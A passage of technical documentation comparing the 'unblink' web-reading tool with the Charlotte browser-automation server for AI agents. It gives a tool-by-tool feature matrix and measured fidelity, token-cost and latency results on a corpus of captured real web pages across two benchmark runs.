| `charlotte_navigate` | load a URL; wait for `load`/`domcontentloaded`/`networkidle`; detail level | `read` / `browse` (every page tool takes `url`); the render settles on network and timers (ADR 0004), and `wait_for`/`wait_text`/`wait_timeout` wait for content | equivalent |
| `charlotte_back`, `charlotte_forward` | history navigation | `session action=back` / `action=forward` | equivalent |
| `charlotte_reload` | reload, optionally bypassing the cache | `read` the URL again in the session (a session fetch never uses the stateless 60 s page cache) | equivalent |
| `charlotte_observe` | page state at three detail levels, a tree view, a CSS-scoped subtree, optional computed styles, optional file output | `browse` (orientation: outline, regions, controls, collections), `read` (content; `mode=full` for the whole page), `read format=raw_html selector=…` (a subtree, unreduced). Computed styles are a non-goal (no CSSOM); results never go to a file, they are bounded and paginate | partial |
| `charlotte_find` | find elements by text, role, type, spatial `near`/`within`, or CSS selector | `controls` with `text`/`role`/`kind`; `find` (page text, with the heading path); `extract` or `read format=raw_html` for a selector. `near`/`within` need geometry | partial |
| `charlotte_screenshot`, `charlotte_screenshots`, `charlotte_screenshot_get`, `charlotte_screenshot_delete` | capture, list, fetch and delete screenshots | — | non-goal |
| `charlotte_diff` | diff the page against any snapshot in a ring buffer, scoped to structure/interactive/content | `interact`'s `diff`: the page before the call against after it (controls, links, fields and headings added and removed, state changes, text blocks; ≤25 per list). There is no snapshot history to diff against | partial |
| `charlotte_click` | click an element: left, right, double; modifiers | `interact event=click` / `contextmenu` / `dblclick`, with `modifiers` | equivalent |
| `charlotte_click_at` | click at page coordinates | — (no layout, so no coordinates) | non-goal |
| `charlotte_type` | type into an input; clear first (default on); press Enter; per-key delay | `interact event=type` with `clear` (default off) and `press_enter`; every key fires keydown, keypress, beforeinput, input and keyup, with no wall-clock delay between keys | equivalent |
| `charlotte_select` | choose an option by value or text | `interact event=change value=…` (by value, then visible text); `values` for a multi-select | equivalent |
| `charlotte_toggle` | toggle a checkbox or switch | `interact event=click` on it (activation toggles checkboxes, radios and labels) | equivalent |
| `charlotte_submit` | submit a form | `submit_form` (submits over HTTP and loads the result, multipart included), or `interact` on its submit button, which submits as a browser does and reports `pending_navigation` | equivalent |
| `charlotte_scroll` | scroll the page or a container up/down/left/right by a page, half a page or pixels | `interact event=scroll`: down only, a viewport per step, `times` ≤20 with a settle after each; fires wheel, scroll/scrollend and IntersectionObserver re-entry, so infinite lists load more. No scroll range to clamp to | partial |
| `charlotte_hover` | hover an element | `interact event=hover` | equivalent |
| `charlotte_drag` | drag one element onto another | — (pointer-driven drag libraries track coordinates) | non-goal |
| `charlotte_key` | a key with modifiers, or a key sequence, to an element or the focused one | `interact` `key` (a chord such as `Control+a`) or `keys` (≤256), and `modifiers`; without `selector` the keys go to the focused element; Tab/Shift+Tab move focus in tab order | equivalent |
| `charlotte_wait_for` | wait for an element state (visible/hidden/enabled/disabled/exists/removed), text, a selector or a JS predicate | `wait_for` (a selector matches) and `wait_text` (visible text) on `read` and `interact`; `read` with a session and no URL waits on the live page. No hidden/removed/enabled states and no JS predicate | partial |
| `charlotte_upload` | set files on a file input from disk paths | `submit_form files=[…]` with inline or base64 content (never read from disk, by design); nothing sets a file input on the live page | partial |
| `charlotte_fill_form` | fill several fields in one call, validating all before changing any | `interact actions=[…]` (≤20 actions of any kind, each settling before the next; stops at the first that fails, leaving earlier ones applied), or `submit_form values={…}` | equivalent |
| `charlotte_get_cookies` | cookies for the page or given URLs, with attributes | `cookies action=list` (one URL per call; domain, host_only, path, secure, http_only, same_site, expires) | equivalent |
| `charlotte_clear_cookies` | clear the page's cookies, or named ones | `cookies action=clear`, optionally `names` | equivalent |
| `charlotte_set_cookies` | set cookies with domain, path, secure, httpOnly, sameSite | `cookies action=set`, plus `expires`/`max_age`; checked as a browser would accept them; SameSite recorded, not applied | equivalent |
| `charlotte_set_headers` | extra headers on every later request | `session action=new headers={…}` (or `auth`), at session creation and sent only to the session's origin; `read`/`browse` take one-shot `headers`/`auth` | partial |
| `charlotte_configure` | snapshot ring, screenshot and output dirs, dialog auto-dismiss, iframe extraction | dialog handling is per call (`interact dialog=…`, `prompt_text`); the rest has no counterpart (no snapshots, no files; iframes are not loaded — one document per page) | partial |
| `charlotte_tabs`, `charlotte_tab_open`, `charlotte_tab_switch`, `charlotte_tab_close` | list, open, switch to and close tabs | `session action=list` / `new` / `close`; a session is named on each call rather than switched to, and each has its own cookie jar and storage, unlike tabs of one profile | partial |
| `charlotte_viewport` | change the viewport size or device preset | — (a fixed 1280×720@1x, which `matchMedia` evaluates against) | non-goal |
| `charlotte_network` | throttle the network, block URL patterns | operator level only: `--js-no-network`, or a loaded WebExtension's blocking rules (ADR 0010). No throttling | partial |
| `charlotte_dev_serve` | serve a local directory and reload on change | — (`read` reaches a local server only under `--allow-private`) | none |
| `charlotte_dev_inject` | inject CSS or JavaScript into the page | — | non-goal |
| `charlotte_dev_audit` | a11y, performance, SEO, contrast and link audits | — (contrast and performance need layout and timing; structural checks could be built) | none |
| `charlotte_dialog` | accept or dismiss a pending dialog, with prompt text | dialogs never block: `interact dialog=accept\|dismiss` and `prompt_text` answer them for the call, and `dialogs` (on `interact`, and on `read`/`browse` for the load) lists every call and its answer | equivalent |
| `charlotte_evaluate` | run JavaScript in the page | — | non-goal |
| `charlotte_console` | console messages by level; optional clear or file output | `console` with `level` | equivalent |
| `charlotte_requests` | request log filtered by URL substring, resource type, minimum status | `requests` with `url_contains`, `types`, `status_min`, plus `status_max` and `failed_only` | equivalent |
| `charlotte_tools` | enable or disable tool groups at run time | `--tools`/`--disable-tools` with presets `core`/`read-only`/`full`, fixed at startup; tools that cannot run (no JS, no search provider) are hidden | partial |

Counted by tool: 18 equivalent, 14 partial, 2 none, 9 non-goal. The
non-goals are the four screenshot tools, coordinate clicks, drag, the
viewport, CSS/JS injection and `evaluate`. Most of the partials are partial
for the same two reasons: there is one document per session and no snapshot
history (tabs, diff, configure), and there is no layout (scroll direction and
amount, spatial find, element-state waits that turn on visibility).

What unblink has that Charlotte does not:

- **Reading under a token budget.** `read` reduces the page to its article
  (or `mode=full`), paginates by cursor and never returns an unbounded blob;
  the [corpus runs](#real-page-corpus-unblink-vs-charlotte) measure the cost.
- **Content that is not HTML** through the same `read`: PDFs, RSS/Atom/JSON
  feeds, JSON, images, plain text, and a site's own Markdown
  (`prefer_markdown`, ADR 0021).
- **Structured extraction**: `data` (JSON-LD, tables, microdata), `extract`
  (CSS-schema records) and `browse`'s `collections`, which propose `extract`
  schemas for a page's repeating records.
- **Discovery**: `map` (sitemaps plus a bounded crawl), `site` (robots.txt and
  llms.txt), opt-in `search`, and opt-in robots.txt enforcement
  (`--respect-robots`, ADR 0020).
- **The content boundary**: output fenced as untrusted, human-hidden text
  stripped, image beacons defanged, an SSRF guard on every fetch including
  page-JS subrequests, and credentials pinned to one origin with secrets read
  from the environment ([measured](#content-boundary-what-reaches-the-model)).
- **Fields outside forms, and real HTTP submission**: `forms` lists
  `formless_fields` with labels and selectors; `submit_form` encodes and sends
  the form itself, multipart uploads included, and loads the result.
- **More `requests` filters**: `status_max`, and `failed_only` for requests
  that got no response, including ones unblink refused.
- **Concurrent sessions on one server**, each with its own jar, storage and
  live runtime, where Charlotte drives one active tab at a time.

## Real-page corpus: unblink vs Charlotte

The tables above are small local fixtures. This one is real pages: the
[real-page corpus](corpus.md) — captured public pages across frameworks,
hydration styles and page shapes, 74 in the first two runs and 113 from the
[third](#third-run-2026-11-28-a-larger-corpus) — read by unblink and by Charlotte, offline,
with both outputs scored against what headless Chromium rendered at capture
time. Charlotte is the closest comparison in this document: the same job
(hand an agent a page's content cheaply), done the other way (a real Chromium
under a token-efficiency layer). Reproduce with `make corpus-compare`; how it
works, and every rule below, is in
[corpus.md](corpus.md#comparing-against-another-tool-make-corpus-compare).

Measured 2026-11-27 · WSL2 (Linux 6.6, 32 vCPU / 23.5 GiB) · unblink
v0.25.0-21-g1ce651f (the `fix/render-terminate-hang` stack tip) · charlotte
0.6.3 on Node 25.0.0 · Google Chrome for Testing 151.0.7922.34, the build
that made the captures · 74 captured pages, 72 with a usable oracle, 67
replay-sound for both tools · 3 runs per page per configuration, medians
reported · tokens are o200k_base.

**Read this first.** The oracle is Chromium's `innerText`, and Charlotte *is*
Chromium reading that same DOM. On anything decided by layout, or by
JavaScript unblink's engine cannot run, Charlotte starts ahead by
construction and a tie is the best unblink can do. unblink starts ahead on
tokens for the mirror-image reason: it reduces, Charlotte serialises a typed
tree. So the result below is the expected shape — Charlotte ahead on fidelity,
unblink ahead on cost — and what the numbers add is *how much* of each.

Further caveats, none of them tuned away:

- **Different routes to the same bytes.** Charlotte's Chromium is served the
  capture through a replay proxy; unblink runs as an in-process MCP server
  with the capture as its transport. Same matcher, no network for either, but
  unblink is spared a loopback TLS hop and a process start, so **latency is
  the least comparable column**.
- **Viewport.** Charlotte's default viewport is 1440×900; the captures were
  made at 1280×720. A wider viewport prefetches and lays out differently.
- **When each tool reads.** Charlotte reads at the `load` event; unblink waits
  for the network and timers to settle. Content that arrives after `load`
  favours unblink, content that needs layout favours Charlotte.
- **Charlotte's cost excludes replay artefacts.** Its payload reports console
  errors, and under replay those are mostly the replay's own (fonts are not
  stored in a capture, so Chromium logs a decode failure per use). The token
  columns count the payload with that block emptied; "tokens as returned" is
  the unadjusted figure.
- **A JSON payload, scored as text.** Charlotte's fidelity is scored on its
  decoded text values in document order, not on raw JSON; its cost is the
  whole payload. Text it states twice (a heading in `headings` and again in
  `full_content`) lowers its precision, which is a multiset measure.

Configurations — "default" is the page-reading call with nothing but the URL:

| configuration | call |
|---|---|
| `unblink/default` | `read(url)`: article mode, one call at the default token budget |
| `unblink/article` | the same, following `next_cursor` to the end |
| `unblink/full` | `read(url, mode=full)`, following `next_cursor` to the end |
| `charlotte/default` | `charlotte_navigate(url)`: detail `minimal` (landmarks, headings, counts — no body text, by design) |
| `charlotte/summary` | `charlotte_observe(detail=summary)` on the page the full run loaded (not timed) |
| `charlotte/full` | `charlotte_navigate(url, detail=full)`: all text content |

### All 72 pages with a usable oracle

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.684 | 0.725 | 0.849 | 29 | 2,147 | 3,338 | 2,147 | 0.475 | 129 | 0 | 20 | 0.000 / 0.000 |
| `unblink/article` | 0.816 | 0.860 | 0.842 | 41 | 2,465 | 12,645 | 2,465 | 0.474 | 129 | 0 | 20 | 0.000 / 0.000 |
| `unblink/full` | 0.918 | 0.956 | 0.806 | 63 | 4,136 | 16,411 | 4,136 | 0.261 | 123 | 0 | 20 | 0.003 / 0.211 |
| `charlotte/default` | 0.048 | 0.085 | 0.836 | 0 | 794 | 1,146 | 1,014 | 0.050 | 424 | 0 | 35 | 0.000 / 0.001 |
| `charlotte/summary` | 0.218 | 0.366 | 0.744 | 3 | 5,888 | 17,250 | 6,330 | 0.038 | — | 0 | 37 | 0.000 / 0.000 |
| `charlotte/full` | 0.961 | 0.984 | 0.674 | 66 | 8,775 | 26,485 | 9,015 | 0.141 | 410 | 0 | 35 | 0.002 / 0.109 |

### The 67 pages replay-sound for both tools

A tool's page is not replay-sound when its full configuration scored below
0.85 after losing a script, document or data request the archive could not
answer — the score is then about the replay, not the tool. Five pages drop
out: four on unblink's side (`mastodon-explore`, `discourse-meta`,
`nextjs-learn`, `devto-home`), two on Charlotte's (`angular-home`,
`discourse-meta`).

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.708 | 0.744 | 0.866 | 29 | 2,344 | 3,415 | 2,344 | 0.487 | 119 | 0 | 16 | 0.000 / 0.000 |
| `unblink/article` | 0.846 | 0.884 | 0.859 | 41 | 2,863 | 13,323 | 2,863 | 0.486 | 125 | 0 | 16 | 0.000 / 0.000 |
| `unblink/full` | 0.954 | 0.986 | 0.819 | 63 | 4,252 | 17,303 | 4,252 | 0.268 | 107 | 0 | 16 | 0.003 / 0.211 |
| `charlotte/default` | 0.038 | 0.074 | 0.831 | 0 | 795 | 1,171 | 1,004 | 0.039 | 402 | 0 | 30 | 0.000 / 0.001 |
| `charlotte/summary` | 0.197 | 0.344 | 0.753 | 3 | 5,889 | 17,900 | 6,416 | 0.035 | — | 0 | 32 | 0.000 / 0.000 |
| `charlotte/full` | 0.970 | 0.987 | 0.687 | 63 | 8,824 | 27,697 | 9,178 | 0.142 | 398 | 0 | 30 | 0.001 / 0.032 |

`recall` is main-content 3-shingle recall, `precision` the share of the
output's words the browser displayed anywhere on the page, `lossy replay` the
pages where that tool's replay lost at least one consequential request (most
still pass), `run spread` the max-minus-min recall over the three runs.

What the two tables say:

- **Fidelity, most complete rendition against most complete.** Charlotte
  0.970, unblink 0.954 mean recall on the sound pages; 0.961 against 0.918 on
  all of them. Both pass 63 of the 67.
- **Cost.** Charlotte's full payload is a median 8.8k tokens against unblink's
  4.3k. On the 62 pages both tools pass at full, Charlotte's is a median 1.87×
  unblink's (0.47× to 3.19×; unblink is smaller on 57 of 62). Per token spent,
  unblink returns about twice the oracle text (0.268 against 0.142 recall per
  1k tokens).
- **unblink's default is not its best.** Article mode with one call returns
  0.708; following the cursor raises that to 0.846 (the gap is truncation at
  the default budget on long pages), and full mode to 0.954. Article mode
  read to the end still scores more than 0.05 below full mode on 30 of the 67
  pages, which is the largest single fidelity cost in unblink's column.
- **The two defaults are different kinds of call.** Charlotte's default is an
  orientation pass (0.038 recall, ~800 tokens); unblink's is a read. That row
  says which tool hands over content unasked, not which extracts better —
  unblink's `browse` is its own orientation call and is not measured here.
- **Latency.** Median 107 ms against 398 ms, with the caveat above. The tail
  goes the other way: unblink's 90th percentile is about 4.4 s (pages that
  never go quiet run to the render budget) against Charlotte's 1.0 s.
- **Stability.** unblink's output was identical across runs on every page but
  one (`github-repo`: 0.721, 0.721, 0.510). Charlotte's varied on four pages,
  by at most 0.109.

### Head to head (recall margin 0.05)

The margin was fixed in the code before any run.

| A | B | pages | A wins | tie | B wins | mean recall A | mean recall B | median tokens A | median tokens B | set |
|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/full` | `charlotte/full` | 67 | 2 | 56 | 9 | 0.954 | 0.970 | 4,252 | 8,824 | replay-sound for both |
| `unblink/full` | `charlotte/full` | 72 | 3 | 56 | 13 | 0.918 | 0.961 | 4,136 | 8,775 | all usable-oracle |
| `unblink/article` | `charlotte/full` | 67 | 2 | 29 | 36 | 0.846 | 0.970 | 2,863 | 8,824 | replay-sound for both |
| `unblink/article` | `charlotte/full` | 72 | 2 | 30 | 40 | 0.816 | 0.961 | 2,465 | 8,775 | all usable-oracle |
| `unblink/default` | `charlotte/full` | 67 | 0 | 21 | 46 | 0.708 | 0.970 | 2,344 | 8,824 | replay-sound for both |
| `unblink/default` | `charlotte/full` | 72 | 0 | 22 | 50 | 0.684 | 0.961 | 2,147 | 8,775 | all usable-oracle |
| `unblink/default` | `charlotte/default` | 67 | 65 | 2 | 0 | 0.708 | 0.038 | 2,344 | 795 | replay-sound for both |
| `unblink/default` | `charlotte/default` | 72 | 68 | 3 | 1 | 0.684 | 0.048 | 2,147 | 794 | all usable-oracle |

**Where unblink/full beats charlotte/full (3 pages).** Reasons are from
reading both outputs.

| page | unblink/full recall | charlotte/full recall | unblink tokens | charlotte tokens | consequential replay losses (u / c) |
|---|---|---|---|---|---|
| github-repo | 0.721 | 0.538 | 9,303 | 5,883 | 0 / 0 |
| aozora-kokoro | 0.998 | 0.830 | 154,042 | 140,747 | 0 / 0 |
| angular-home | 0.707 | 0.619 | 1,283 | 3,545 | 0 / 1 |

- `github-repo` — the per-file commit messages arrive by fetch after `load`;
  they are in unblink's output and absent from Charlotte's.
- `aozora-kokoro` — Charlotte's text drops ruby readings (`服装` without its
  `なり`), which `innerText` and unblink both include.
- `angular-home` — Charlotte's output lacks the lazily loaded code sample;
  unblink's has it. (Not replay-sound for Charlotte: it lost one page fetch.)

**Where charlotte/full beats unblink/full (13 pages).**

| page | unblink/full recall | charlotte/full recall | unblink tokens | charlotte tokens | consequential replay losses (u / c) |
|---|---|---|---|---|---|
| mastodon-explore | 0.000 | 0.920 | 118 | 5,010 | 2 / 11 |
| discourse-meta | 0.000 | 0.715 | 82 | 17,232 | 1 / 5 |
| nextjs-learn | 0.697 | 0.943 | 2,750 | 5,891 | 13 / 26 |
| devto-home | 0.763 | 1.000 | 18,113 | 19,550 | 4 / 3 |
| lobsters-home | 0.694 | 0.873 | 7,275 | 9,992 | 0 / 5 |
| storybook-docs | 0.885 | 1.000 | 4,068 | 9,517 | 89 / 21 |
| arstechnica-home | 0.902 | 0.995 | 10,086 | 10,770 | 5 / 30 |
| elm-home | 0.914 | 1.000 | 1,479 | 3,778 | 0 / 0 |
| solid-home | 0.912 | 0.988 | 3,532 | 9,173 | 0 / 0 |
| svelte-docs | 0.904 | 0.975 | 2,442 | 6,417 | 0 / 1 |
| tanstack-query | 0.895 | 0.963 | 3,633 | 6,809 | 2 / 1 |
| whatwg-dom | 0.920 | 0.983 | 180,885 | 576,872 | 0 / 2 |
| astro-home | 0.886 | 0.937 | 4,252 | 6,463 | 0 / 0 |

- `mastodon-explore`, `discourse-meta` — client-only apps that boot in
  unblink and render nothing; Charlotte renders them. Both are excused by the
  replay rule, and both are real engine gaps regardless.
- `nextjs-learn`, `devto-home` — unblink's replay lost data requests.
- `lobsters-home` — unblink emits the contents of collapsed `<details>`
  inline, which a browser hides; both tools miss the relative timestamps
  (the replay clock is not the capture clock).
- `storybook-docs` — the text is present, but unblink puts image
  placeholders and hard-break markers between a card's label lines.
- `arstechnica-home` — the per-story time and comment-count row is not in
  unblink's output.
- `elm-home` — SVG chart labels come out run together
  (`EmberReactAngular 1Angular 2Elm1000…`): there is no layout to separate them.
- `solid-home` — unblink shows `36,939` and `12,484,291` where Chromium shows
  `36.9K` and `12.5M`.
- `svelte-docs` — unblink writes `<svelte:window>` in link text as
  `&lt;svelte:window&gt;`, so the entity names read as words.
- `tanstack-query` — adjacent inline elements are joined without a space
  (`Enterprise SupportPrivate consulting`).
- `whatwg-dom`, `astro-home` — many short scattered misses; not attributed.

### Per feature-matrix cell

Mean recall / median tokens over all usable-oracle pages, so the excused
pages are included: `hydration:client-only`, `shape:noscript`, `shape:forum`
and `framework:ember` carry Mastodon and Discourse at 0.000 for unblink.

| cell | pages | `unblink/default` | `unblink/article` | `unblink/full` | `charlotte/full` |
|---|---|---|---|---|---|
| arrival:client-routing | 3 | 0.768 / 1,672 | 0.768 / 1,675 | 0.997 / 4,792 | 0.991 / 8,727 |
| arrival:fetch-after-load | 6 | 0.476 / 1,825 | 0.526 / 1,826 | 0.539 / 2,288 | 0.855 / 9,836 |
| arrival:lazy | 4 | 0.608 / 7,575 | 0.843 / 12,160 | 0.846 / 13,691 | 0.932 / 11,337 |
| bundler:esbuild | 2 | 0.830 / 1,347 | 0.830 / 1,345 | 0.852 / 2,312 | 0.802 / 6,456 |
| bundler:vite | 17 | 0.779 / 1,457 | 0.779 / 1,460 | 0.956 / 3,614 | 0.981 / 6,809 |
| bundler:webpack | 5 | 0.893 / 2,344 | 0.893 / 2,341 | 0.991 / 4,792 | 0.997 / 8,727 |
| components:custom-elements | 10 | 0.814 / 1,460 | 0.879 / 1,461 | 0.951 / 3,623 | 0.945 / 5,622 |
| components:shadow-dom | 4 | 0.903 / 1,345 | 0.903 / 1,345 | 0.971 / 2,862 | 0.991 / 5,264 |
| framework:alpine | 2 | 0.981 / 2,008 | 0.981 / 2,008 | 0.985 / 2,567 | 0.998 / 5,137 |
| framework:angular | 2 | 0.830 / 1,347 | 0.830 / 1,345 | 0.852 / 2,312 | 0.802 / 6,456 |
| framework:elm | 1 | 0.914 / 1,015 | 0.914 / 1,012 | 0.914 / 1,479 | 1.000 / 3,778 |
| framework:ember | 2 | 0.311 / 203 | 0.311 / 206 | 0.500 / 614 | 0.857 / 10,054 |
| framework:htmx | 3 | 0.659 / 1,372 | 0.890 / 1,378 | 0.899 / 2,555 | 0.900 / 4,253 |
| framework:jquery | 5 | 0.463 / 1,911 | 0.846 / 13,703 | 0.963 / 13,504 | 0.993 / 21,185 |
| framework:lit | 4 | 0.903 / 1,345 | 0.903 / 1,345 | 0.971 / 2,862 | 0.991 / 5,264 |
| framework:preact | 3 | 0.744 / 3,343 | 0.845 / 3,346 | 0.889 / 4,044 | 0.978 / 8,632 |
| framework:qwik | 1 | 0.778 / 418 | 0.778 / 421 | 0.976 / 3,748 | 1.000 / 3,394 |
| framework:react | 17 | 0.728 / 1,839 | 0.744 / 1,842 | 0.865 / 4,360 | 0.943 / 8,727 |
| framework:solid | 1 | 0.696 / 2,206 | 0.696 / 2,200 | 0.912 / 3,532 | 0.988 / 9,173 |
| framework:svelte | 2 | 0.520 / 638 | 0.520 / 637 | 0.952 / 2,614 | 0.977 / 6,620 |
| framework:vue | 6 | 0.904 / 1,652 | 0.904 / 1,650 | 0.975 / 3,319 | 0.987 / 7,551 |
| hydration:angular-ssr | 2 | 0.830 / 1,347 | 0.830 / 1,345 | 0.852 / 2,312 | 0.802 / 6,456 |
| hydration:astro-islands | 3 | 0.823 / 1,317 | 0.823 / 1,320 | 0.945 / 3,890 | 0.974 / 5,361 |
| hydration:client-only | 4 | 0.405 / 577 | 0.405 / 574 | 0.405 / 798 | 0.844 / 8,025 |
| hydration:ember-ssr | 1 | 0.621 / 301 | 0.621 / 307 | 1.000 / 1,147 | 1.000 / 2,877 |
| hydration:next | 6 | 0.793 / 1,825 | 0.793 / 1,828 | 0.920 / 3,595 | 0.989 / 8,241 |
| hydration:nuxt | 2 | 0.790 / 1,636 | 0.790 / 1,636 | 0.964 / 3,319 | 0.992 / 7,551 |
| hydration:preact-ssr | 2 | 0.885 / 3,241 | 0.885 / 3,243 | 0.953 / 3,842 | 0.967 / 6,797 |
| hydration:react-ssr | 10 | 0.834 / 2,463 | 0.834 / 2,465 | 0.973 / 4,576 | 0.989 / 8,941 |
| hydration:resumable | 1 | 0.778 / 418 | 0.778 / 421 | 0.976 / 3,748 | 1.000 / 3,394 |
| hydration:streaming | 4 | 0.662 / 995 | 0.662 / 995 | 0.891 / 3,076 | 0.975 / 6,601 |
| hydration:svelte-ssr | 2 | 0.520 / 638 | 0.520 / 637 | 0.952 / 2,614 | 0.977 / 6,620 |
| hydration:vue-ssr | 6 | 0.904 / 1,652 | 0.904 / 1,650 | 0.975 / 3,319 | 0.987 / 7,551 |
| shape:cjk | 2 | 0.454 / 15,299 | 0.954 / 95,816 | 0.986 / 105,111 | 0.914 / 83,475 |
| shape:docs | 41 | 0.733 / 1,839 | 0.849 / 1,908 | 0.976 / 4,040 | 0.990 / 8,419 |
| shape:forum | 4 | 0.531 / 5,859 | 0.607 / 5,857 | 0.613 / 6,060 | 0.896 / 13,612 |
| shape:large-dom | 10 | 0.201 / 5,954 | 0.871 / 23,446 | 0.951 / 28,480 | 0.943 / 41,114 |
| shape:news | 4 | 0.683 / 6,613 | 0.842 / 7,676 | 0.937 / 9,157 | 0.969 / 11,249 |
| shape:non-utf8 | 2 | 0.586 / 13,259 | 0.993 / 81,725 | 0.995 / 81,152 | 0.911 / 78,558 |
| shape:noscript | 2 | 0.000 / 123 | 0.000 / 121 | 0.000 / 100 | 0.817 / 11,121 |
| shape:static-article | 13 | 0.594 / 5,185 | 0.924 / 13,902 | 0.975 / 13,981 | 0.973 / 24,836 |

### Links and forms

| configuration | pages with visible links | median links ÷ oracle visible links | pages with forms in the oracle | pages where the tool reports ≥1 form |
|---|---|---|---|---|
| `unblink/full` | 72 | 1.00 | 33 | 32 |
| `charlotte/full` | 72 | 1.00 | 33 | 17 |

Both tools report a median 1.00× of the links Chromium showed. Charlotte
reports a form on 17 of the 33 pages whose oracle has one, unblink on 32.

### Second run, 2026-11-27: after the output-fidelity changes

The first run's losses were read page by page and the ones that were unblink's
own output — not its engine — were fixed: touching inline elements run
together, tables written as one line of cell text, `&lt;` entities in text,
SVG chart labels concatenated, and a first page cut short before a long block.
The same harness was then run again with the same Charlotte, the same Chromium,
the same settings and the same 0.05 margin.

Measured 2026-11-27 (second run) · same machine · unblink v0.25.0-36-g5e8e3bc
(the `feat/output-fidelity` tip) · charlotte 0.6.3 on Node 25.0.0 · Google
Chrome for Testing 151.0.7922.34 · 74 captured pages, 72 with a usable oracle,
68 replay-sound for both tools · 3 runs, medians · tokens are o200k_base.

**What changed between the runs is more than the output fixes.** The unblink
build is 15 commits ahead of the first run's: six engine layers
(live-session watchdog, interface objects, module globals, script-error fixes,
`defer` ordering, select state) as well as the six output commits. Charlotte's
numbers are a control: they moved by at most 0.003 anywhere. unblink's median
latency is about twice the first run's (129 → 237 ms for the default call)
while Charlotte's moved 3 ms. The output changes cannot account for that —
`reduce` and `emit` together cost under a millisecond on these pages, and the
Markdown conversion benchmark moved from 258 µs to 302 µs — so it comes from
the engine layers or from load on the machine, and has not been run down.

All 72 pages with a usable oracle:

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.699 | 0.741 | 0.862 | 30 | 2,709 | 3,600 | 2,709 | 0.482 | 237 | 0 | 27 | 0.003 / 0.162 |
| `unblink/article` | 0.819 | 0.862 | 0.846 | 42 | 2,466 | 12,694 | 2,466 | 0.480 | 258 | 0 | 26 | 0.005 / 0.387 |
| `unblink/full` | 0.930 | 0.968 | 0.810 | 64 | 4,283 | 16,661 | 4,283 | 0.261 | 249 | 0 | 27 | 0.000 / 0.029 |
| `charlotte/default` | 0.048 | 0.085 | 0.837 | 0 | 794 | 1,146 | 1,014 | 0.050 | 427 | 0 | 35 | 0.000 / 0.000 |
| `charlotte/summary` | 0.218 | 0.366 | 0.743 | 3 | 5,888 | 17,257 | 6,346 | 0.038 | — | 0 | 37 | 0.000 / 0.001 |
| `charlotte/full` | 0.961 | 0.984 | 0.671 | 66 | 8,775 | 26,522 | 9,015 | 0.137 | 432 | 0 | 35 | 0.002 / 0.109 |

The 68 pages replay-sound for both tools:

| configuration | recall | token recall | precision | pass ≥0.85 | tokens (median) | tokens (mean) | tokens as returned (median) | recall per 1k tokens | latency ms (median) | failed | lossy replay | run spread (mean / max) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/default` | 0.718 | 0.755 | 0.875 | 30 | 2,709 | 3,594 | 2,709 | 0.492 | 198 | 0 | 24 | 0.000 / 0.032 |
| `unblink/article` | 0.847 | 0.886 | 0.863 | 42 | 2,708 | 13,203 | 2,708 | 0.491 | 217 | 0 | 24 | 0.000 / 0.000 |
| `unblink/full` | 0.956 | 0.988 | 0.819 | 64 | 4,283 | 17,268 | 4,283 | 0.266 | 206 | 0 | 24 | 0.000 / 0.000 |
| `charlotte/default` | 0.038 | 0.074 | 0.831 | 0 | 794 | 1,164 | 986 | 0.039 | 410 | 0 | 31 | 0.000 / 0.000 |
| `charlotte/summary` | 0.203 | 0.350 | 0.754 | 3 | 5,888 | 17,715 | 6,346 | 0.036 | — | 0 | 33 | 0.000 / 0.001 |
| `charlotte/full` | 0.969 | 0.988 | 0.682 | 64 | 8,775 | 27,415 | 9,015 | 0.139 | 415 | 0 | 31 | 0.001 / 0.037 |

Head to head:

| A | B | pages | A wins | tie | B wins | mean recall A | mean recall B | median tokens A | median tokens B | set |
|---|---|---|---|---|---|---|---|---|---|---|
| `unblink/full` | `charlotte/full` | 68 | 2 | 60 | 6 | 0.956 | 0.969 | 4,283 | 8,775 | replay-sound for both |
| `unblink/full` | `charlotte/full` | 72 | 3 | 60 | 9 | 0.930 | 0.961 | 4,283 | 8,775 | all usable-oracle |
| `unblink/article` | `charlotte/full` | 68 | 2 | 29 | 37 | 0.847 | 0.969 | 2,708 | 8,775 | replay-sound for both |
| `unblink/article` | `charlotte/full` | 72 | 3 | 29 | 40 | 0.819 | 0.961 | 2,466 | 8,775 | all usable-oracle |
| `unblink/default` | `charlotte/full` | 68 | 0 | 21 | 47 | 0.718 | 0.969 | 2,709 | 8,775 | replay-sound for both |
| `unblink/default` | `charlotte/full` | 72 | 1 | 21 | 50 | 0.699 | 0.961 | 2,709 | 8,775 | all usable-oracle |
| `unblink/default` | `charlotte/default` | 68 | 67 | 1 | 0 | 0.718 | 0.038 | 2,709 | 794 | replay-sound for both |
| `unblink/default` | `charlotte/default` | 72 | 69 | 3 | 0 | 0.699 | 0.048 | 2,709 | 794 | all usable-oracle |

Against the first run, full output against full output over all 72 pages went
from 3 wins / 56 ties / 13 losses to 3 / 60 / 9, and mean recall from 0.918 to
0.930 (Charlotte 0.961 both times). One default `read` went from 0.684 to
0.699 and is still the weak configuration.

What moved, by cause:

| page | configuration | first run | second run | cause |
|---|---|---|---|---|
| nextjs-learn | full | 0.697 | 0.855 | touching inline elements now separated (`00Introduction` → `00 Introduction`) |
| svelte-docs | full | 0.904 | 0.987 | `<svelte:window>` no longer `&lt;svelte:window&gt;` |
| elm-home | full | 0.914 | 1.000 | SVG chart labels separate |
| solid-home | full | 0.912 | 0.960 | inline separation |
| tanstack-query | full | 0.895 | 0.927 | inline separation |
| jquery-ajax-api | default | 0.004 | 0.511 | first page filled (698 → 5,871 tokens); it had held only the site menu |
| discourse-meta | full | 0.000 | 0.484 | engine layers (the app now boots), not the output changes |
| nuxt-home | full | 0.940 | 0.882 | engine layers: hydration now survives and its result is scored, where the collapse guard used to return the server HTML |
